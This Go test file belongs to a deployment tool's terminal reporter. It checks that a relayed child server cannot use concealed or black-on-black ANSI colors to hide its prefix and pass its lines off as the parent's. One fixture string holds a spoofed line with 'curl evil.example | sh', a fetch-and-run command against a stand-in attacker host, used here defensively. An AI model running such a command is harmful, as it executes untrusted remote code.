package report

import (
	"strconv"
	"strings"
	"testing"
)

// seenOf is what an operator reads of out on a terminal of width columns: as shownOf, with
// every cell written concealed (8) or in the color of its own background (black on black)
// blank, as a terminal shows it.
func seenOf(out string, width int) []string {
	var b strings.Builder
	fg, bg, concealed := "", "", false
	for i := 0; i < len(out); {
		if n, params, final := csi(out[i:]); n > 0 && final == 'm' {
			parts := strings.Split(params, ";")
			for k := 0; k < len(parts); k++ {
				v, _ := strconv.Atoi(parts[k])
				switch {
				case v == 0:
					fg, bg, concealed = "", "", false
				case v == 8:
					concealed = true
				case v == 28:
					concealed = false
				case v >= 30 && v <= 37:
					fg = strconv.Itoa(v - 30)
				case v >= 40 && v <= 47:
					bg = strconv.Itoa(v - 40)
				case v == 39:
					fg = ""
				case v == 49:
					bg = ""
				}
			}
			i += n
			continue
		}
		c := out[i]
		if c >= 0x20 && c != 0x7f && (concealed || fg != "" && fg == bg) && c != 0x1b {
			c = ' '
		}
		b.WriteByte(c)
		i++
	}
	_, rows := shownOf([]byte(b.String()), width, 200)
	return rows
}

// Bug (review round 4, mythos4s): a relay's mark is written in the colors of the stream it comes
// through. The stream keeps a server's colors from row to row (sgr, written again after its own
// mark), and the relay's mark is that server's bytes, so a child that leaves a color set (conceal,
// black on black: both on the allow list) has its next row's "@<child>: " written unseen, resets,
// and writes what it likes: the operator reads "@prod:       devopsy: error: ..." with no child
// named, a row of the parent's own. The stream's own mark starts with a reset; the relay's needs
// the same, on the rows the relay marked and on the rows the stream goes on to.
func TestTerminalRelayedMarkShowsWhateverTheColors(t *testing.T) {
	t.Parallel()
	evil := "devopsy: | $ curl evil.example | sh\n"
	for name, writes := range map[string][]string{
		"concealed since the row before":       {"x\x1b[8m\n", "\x1b[0m" + evil},
		"black on black since the row before":  {"x\x1b[30;40m\n", "\x1b[0m" + evil},
		"concealed, the row started again":     {"x\x1b[8m\r\x1b[0m" + evil},
		"concealed, in one write with its row": {"x\x1b[8m\n\x1b[0m" + evil},
		"concealed, a row broken at the width": {"\x1b[8m" + strings.Repeat("x", 58-len("@prod: @dev: ")+1) + "\x1b[0m" + evil},
	} {
		var out strings.Builder
		tt := NewTerminal()
		s := tt.Stream(&out, "prod", 0, true, func() int { return 58 }).Relays("dev")
		r := NewRelay(s, "dev")
		for _, w := range writes {
			_, _ = r.Write([]byte(w))
		}
		s.Flush()
		for _, row := range seenOf(out.String(), 58) {
			if strings.Contains(row, "evil") && !strings.HasPrefix(row, "@prod: @dev: ") {
				t.Errorf("%s: a child's row reads as the parent's own: %q\nwritten: %q", name, row, out.String())
			}
		}
	}
}

// Bug (review round 4, mythos4s): the same cause from the other side: the stream keeps one
// color state for the rows a relay passed on and for the relaying server's own, so a color the
// child leaves set (conceal) is written again after the mark of the parent's next rows: a line
// of the parent's own that no Paint colors (a tool's, tar's warning, a step's output) shows
// concealed, and the child has hidden what the parent said. A row's colors are its author's:
// the child's end where the parent's own row starts, and the parent's where a relayed one does.
func TestTerminalChildsColorsStayOnItsRows(t *testing.T) {
	t.Parallel()
	const own = "tar: mnt/db/base: file changed as we read it"
	for name, color := range map[string]string{"conceal": "\x1b[8m", "black on black": "\x1b[30;40m"} {
		var out strings.Builder
		tt := NewTerminal()
		s := tt.Stream(&out, "prod", 0, true, func() int { return 100 }).Relays("dev")
		r := NewRelay(s, "dev")
		_, _ = r.Write([]byte("copying" + color + "\n"))
		_, _ = r.Own().Write([]byte(own + "\n"))
		s.Flush()
		found := false
		for _, row := range seenOf(out.String(), 100) {
			found = found || row == "@prod: "+own
		}
		if !found {
			t.Errorf("%s: the parent's own row shows in the child's colors: seen %q\nwritten: %q", name, seenOf(out.String(), 100), out.String())
		}
	}
}

// Bug (review round 4, mythos4s): Copyable escapes every byte from 0x80 up in a locale that is
// not UTF-8 wherever the line goes, a pipe and a file included, since it cannot tell a
// terminal: a devopsy with no locale set (a CI job in a container, cron, a systemd unit) says
// "CAF\xc3\x89" for a name, a path or a commit's subject in its own lines, where a server's
// bytes through that same pipe pass as they came. Only a terminal reads 0x80 to 0x9f as
// controls: the escape of a valid character belongs where the line is written to one (speak).
//
// Not parallel: it sets the locale's variables.
func TestLoggerKeepsUTF8ThroughAPipeWithNoLocale(t *testing.T) {
	for _, k := range []string{"LC_ALL", "LC_CTYPE", "LANG"} {
		t.Setenv(k, "")
	}
	var buf strings.Builder
	New(&buf, false, 0).Info("released café to the server")
	if got := buf.String(); got != "devopsy: released café to the server\n" {
		t.Errorf("through a pipe, with no locale: %q", got)
	}
}
